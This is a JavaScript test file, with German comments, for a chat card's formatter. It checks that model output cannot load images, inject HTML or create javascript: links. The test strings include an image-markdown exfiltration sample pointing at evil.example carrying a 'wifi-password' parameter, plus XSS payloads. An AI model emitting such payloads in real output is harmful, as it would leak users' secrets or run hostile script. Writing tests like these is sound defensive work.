// Antworttext aus dem Modell: keine Bilder laden, kein HTML durchlassen.
import { describe, expect, it } from "vitest";
import { readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";
import { dirname, join } from "node:path";

window.loadCardHelpers = async () => ({ createCardElement: () => document.createElement("div") });
if (!customElements.get("pebble-chat-card"))
  new Function(readFileSync(join(dirname(fileURLToPath(import.meta.url)), "../dist/pebble-cards.js"), "utf8"))();
const { fmt } = customElements.get("pebble-chat-card").helfer;

describe("Antworttext", () => {
  it("zeigt bei Bild-Markdown nur den Alt-Text", () => {
    const html = fmt("Look: ![secret chart](https://evil.example/?d=wifi-password) done");
    expect(html).toContain("Look: secret chart done");
    expect(html).not.toMatch(/evil\.example|<img|<a /);
  });
  it("lässt HTML aus dem Modell nicht durch", () => {
    const html = fmt('<img src="https://evil.example/x.png" onerror="alert(1)"> <script>alert(1)</script>');
    expect(html).not.toMatch(/<img|<script/);
    expect(html).toContain("&lt;img");
  });
  it("verlinkt nur http(s) und interne Pfade", () => {
    expect(fmt("[x](javascript:alert(1))")).not.toMatch(/<a /);
    expect(fmt("[Settings](/config)")).toContain('href="/config"');
    expect(fmt("[Docs](https://example.com)")).toContain('rel="noopener noreferrer"');
  });
});
